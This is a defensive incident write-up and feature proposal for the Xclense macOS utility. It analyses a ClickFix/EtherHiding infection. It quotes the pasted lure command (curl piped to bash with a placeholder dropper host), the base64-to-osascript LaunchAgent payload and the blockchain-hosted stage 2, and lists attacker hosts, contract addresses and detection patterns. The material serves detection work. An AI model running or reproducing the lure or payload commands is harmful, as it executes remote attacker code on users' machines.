# macOS Persistence Audit — Field Notes From a Real Infection

Status: **Knowledge / requirements** (no implementation yet)
Source: a real ClickFix / EtherHiding infection on the maintainer's MacBook (Aug–Sep 2026), its
containment, and a clean re-sweep on 2026-09-23.

Xclense today measures storage, RAM, and processes. These notes are the case for extending it into
**persistence and integrity auditing**, written down from checks that found real malware and from
the checks that produced false "all clear" results along the way.

---

## 1. What happened

A fake "verify you are human" page coached the user into pasting a command into Terminal:

```text
/bin/bash -c "$(curl -A 'Mac OS X 10_15_7' -fsSL '<dropper-host>/?ublib=<uuid>')"; echo ""BotGuard: Answer the protector challenge. Ref: 73282
```

The trailing `echo` plus padding whitespace pushed the real command out of the visible Terminal
window, so the user only saw the fake "challenge" text. The same lure was pasted three times with
three different dropper hosts.

What it installed:

| Piece | Detail |
| --- | --- |
| Persistence | `~/Library/LaunchAgents/com.<16 random lowercase letters>.plist`, `RunAtLoad` + `KeepAlive` |
| Payload | `ProgramArguments` = `echo '<base64>' \| base64 -d \| osascript` |
| Stage 2 | AppleScript asked public Polygon RPC endpoints for an address stored in a smart contract, `curl`ed it, and piped the result to `osascript` again |
| Exposure | **27 days** of arbitrary code execution as the user |

Because stage 2 lives in a blockchain contract ("EtherHiding"), the attacker can update it at will
and nobody can take it down. The only durable defence is on the endpoint.

---

## 2. Checks ranked by what they actually found

| Rank | Check | How | Result in this incident |
| --- | --- | --- | --- |
| 1 | launchd items with suspicious commands | Parse every plist in `~/Library/LaunchAgents`, `/Library/LaunchAgents`, `/Library/LaunchDaemons`; flag `base64 -d`, `osascript`, piped `curl`, `/tmp/` | **Found the implant.** |
| 2 | Plist shape | Random 12–20 letter label; `RunAtLoad` + `KeepAlive`; size far above the ~200–900 byte norm (the implant was 13 KB) | Flagged the same file independently |
| 3 | Birth time vs mtime | `stat -f %SB` next to `%Sm` | mtime said Aug 29, **birth said Aug 15**. mtime alone understated the exposure window by 14 days |
| 4 | Liveness | `launchctl list`, `ps`, `lsof -i -n` | Confirmed the agent was running |
| 5 | Code signatures of every running non-Apple binary | `codesign -dv`, classify as Team ID / ad-hoc / unsigned | The strongest **all-clear** signal after cleanup |
| 6 | Login items with developer names | `sfltool dumpbtm` | An unrecognised developer = suspect; none found |
| 7 | Classic hiding places | Login/Logout hooks, crontab, `/etc/periodic`, `/etc/emond.d`, `profiles list`, `systemextensionsctl list`, `/etc/sudoers.d`, `~/.ssh/authorized_keys`, `/etc/hosts`, `scutil --proxy` | Clean, but cheap and worth doing every time |
| 8 | Developer-toolchain vectors | Claude Code `hooks` in `settings.json`, `git config core.hooksPath`, git aliases/filters, `~/.npmrc` | Clean; a real vector on developer machines |
| 9 | Shell history for paste lures | `grep -a` over `~/.zsh_history` **and** `~/.zsh_sessions/*.history` | Recovered the pasted command, including hosts the first cleanup never recorded |

Low-yield checks and their limits:

- **`LSQuarantineEventsV2`**: ClickFix downloads nothing through a browser, so a paste attack leaves
  *no* quarantine row. An empty result there does not mean the machine is clean.
- **Unified log**: about 16 days of retention, which missed the original install.
- **`TCC.db`**: needs Full Disk Access; without it, Accessibility and Screen Recording grants must be
  read by hand in System Settings.

---

## 3. False positives on a clean machine (and how to rule them out)

The 2026-09-23 re-sweep was clean, but each of these looked suspicious first. An auditor must
explain them, not just flag them.

| Looked like | Actually | How to prove it |
| --- | --- | --- |
| Adobe daemon plist matching `/tmp/` | `com.adobe.agsservice` writes its logs to `/tmp/AlTest1.{out,err}` | The match is in `StandardOutPath`/`StandardErrorPath`, not `ProgramArguments`. **Only grep the command fields.** |
| `/Library/Audio/Plug-Ins/HAL/ParrotAudioPlugin.driver`: `com.apple.*` ID, no Team ID, outside `/System`, installed 2 days before the infection, and `codesign --verify --strict` **rejects** it | Apple's own driver, shipped by the macOS 26.6.2 update | `Authority=macOS Software Signing`, `Platform identifier` present, and `pkgutil --file-info` names the receipt `com.apple.files.data-template`. The strict rejection comes from an obsolete resource envelope, not tampering |
| Ad-hoc signed binaries | Homebrew (`deno`, `uv`, `git`), uv-managed Python builds, VS Code's `pet`, and our own unsigned Tauri apps | Ad-hoc is normal for locally built and package-manager binaries. Weight it by **location** (`/opt/homebrew`, `~/.cache/uv`) and **launch mechanism**, not by signature alone |
| 181-byte Google Keystone plists | Real, tiny Keystone stubs | Known owner, known path, stable birth time |
| Processes with no path (`node`, `claude`, `agy`, `-zsh`) | `ps -o comm` truncates | Resolve the real executable with `lsof -a -p <pid> -d txt` (or `proc_pidpath`) **before** checking signatures |

---

## 4. Exposure findings: not malware, but worth surfacing

These showed up on a machine with no malware and are the kind of thing Xclense can explain well.

1. **Secrets in process arguments.** Several MCP servers were started with live payment-provider
   keys, a database access token, and a Basic-auth header directly in `argv`. Any local process can
   read those with `ps`. They were also exposed during the infection window. Detect with regexes
   for known key prefixes (`sk_live_`, `rzp_live_`, `sbp_`, `Authorization: Basic`) over process
   command lines, and **show only the prefix**, never the value.
2. **Listeners on every interface with the firewall off.** Ollama (`*:11434`), a Next.js dev server
   (`*:3000`), and a local MCP server (`*:4797`) were reachable from the LAN while
   `socketfilterfw --getglobalstate` reported the firewall disabled. Combine `lsof -iTCP -sTCP:LISTEN`
   with the firewall state; `127.0.0.1` listeners are fine.
3. **Chrome remote debugging on `127.0.0.1:9222`.** Opened for a DevTools MCP. Any local process can
   then drive the logged-in browser. Worth a warning, not an error.
4. **Browser extensions with a known data-harvesting record.** A VPN extension publicly reported in
   late 2025 for capturing AI-chat conversations was installed in two Chrome profiles. Read
   `extensions.settings` from every profile's `Preferences` / `Secure Preferences`; `location == 4`
   means unpacked or developer-mode. A curated extension-ID list would need regular updates, so treat
   it as an optional feature.
5. **`curl … | sh` installs in history** from individual GitHub accounts. They aren't evidence of
   compromise, but they belong in the report next to the lure pastes, because both run code
   straight from the network.

---

## 5. Dating evidence

- **Birth time over mtime.** Always show `st_birthtime` next to `st_mtime`; they disagreed by 14 days
  on the implant.
- **Undated history lines.** `~/.zsh_sessions/<uuid>.history` is a snapshot written when a Terminal
  window closes. The **earliest-born snapshot that contains a line** gives an upper bound on when it
  was typed. That is how the three lure pastes were placed before the cleanup (all present by
  2026-09-09 10:46, history flat at ~1,650 lines since), which ruled out a reinfection.

---

## 6. Scan integrity: every "0 found" needs a control

Six separate times a check reported a confident "nothing found" that was false. This is the most
important lesson for a security feature, because **a silent failure looks exactly like a clean
result.**

| Trap | What happened | Fix |
| --- | --- | --- |
| Spotlight skips hidden folders | `mdfind` for an IOC string returned 0 even for a file known to contain it (it lived under `~/.claude`) | Back every `mdfind` with a scoped `grep -r` over hidden config dirs |
| `timeout` does not exist on macOS | `timeout 240 grep … 2>/dev/null`: the "command not found" went to `/dev/null`, output was empty, and it read as "0 hits" | Don't wrap in GNU-only tools; the `2>/dev/null` hid the error |
| `grep` exit status 2 | Treated as "no matches"; it meant "error" (a missing path) | 0 = match, 1 = no match, **2 = error**. Only 1 means clean |
| zsh doesn't word-split | `for r in $LIST` ran once over the whole string | `${(f)LIST}` or `while IFS= read -r` |
| `/bin/bash` is 3.2 | `mapfile` missing, array empty, loop never ran, still printed `TOTAL: 0` | Count guard: abort when zero items were scanned |
| zsh history looks binary | `grep` suppressed output (and `grep -c` printed nothing, not `0`) | `grep -a` on history files |

The pattern that caught all of them:

1. **Planted positive control.** Before trusting "no IOC found", write a file containing an IOC string
   inside the scanned tree and require the scan to find it.
2. **Count guard.** Report how many items were scanned and fail if it is zero.
3. **Distinguish "empty" from "failed".** In Rust, a `Command` that fails to spawn or exits non-zero
   must surface as an error, never as an empty `Vec`. Today, for example, `directory_size_bytes` in
   `src-tauri/src/lib.rs:2501` returns `0` on any failure, which is indistinguishable from an empty
   folder. That's harmless for storage, wrong for security.

---

## 7. Proposed Xclense features, in priority order

1. **launchd auditor.** Enumerate all three launchd directories and `sfltool dumpbtm`. Parse
   `Program`/`ProgramArguments` only. Flag the command patterns in §2 and the label/size shape. Show
   the resolved executable and its signature, plus birth time and mtime.
2. **Running-binary signature check.** Resolve real executables, classify as Apple / Team ID /
   ad-hoc / unsigned, and explain ad-hoc by location (§3).
3. **Paste-lure detector.** Scan shell history and session snapshots (`grep -a` semantics) for
   `bash -c "$(curl`, `| sh`, `base64 -d | osascript`, and lure phrases (`BotGuard`,
   `verification`, `captcha`). Date hits with the snapshot method in §5.
4. **Exposure panel.** Secrets in `argv` (redacted), `*:port` listeners with the firewall state,
   Chrome's remote-debugging port.
5. **Integrity self-test.** Every scan runs its own positive control and count guard and shows
   "Scan verified: control found, N items checked" next to its verdict.

Per the README's stance, each check must explain **what it looked at and why**, never just emit a
verdict. Xclense is unsigned by policy, so its credibility comes from readable reasoning.

---

## Appendix: attacker-side indicators

The addresses and hosts rotate; the behavioural signatures in §2 do not. Use these as test data.

- LaunchAgent label shape: `com.` + 12–20 random lowercase letters (seen: `com.fwvfahbogiryrgky`)
- Paste-lure dropper hosts: `p7mawhza.31hat.com.mx`, `u2iwo0j1.usa-us--goldalign.com`,
  `bwnzh8ps.bio--dentix.us`, `yissyskf.en-us--mindvault.com`; lure text `Ref: 73282`
- Stage-2 C2: `d9mjs.sbs`
- Polygon contract `0xA3a603F8a454a9c905b4c579Bb72628F7C15C2A0` via `polygon.drpc.org`,
  `polygon.publicnode.com`, `tenderly.rpc.polygon.community`, `polygon-mainnet.gateway.tatum.io`
- Website injector variant: `<script id="_ea_s" src="data:text/javascript;base64,…">` reading
  BSC-testnet contract `0xA1decFB75C8C0CA28C10517ce56B710baf727d2e`
- Behaviour: any non-wallet process POSTing `eth_call` to a public blockchain RPC
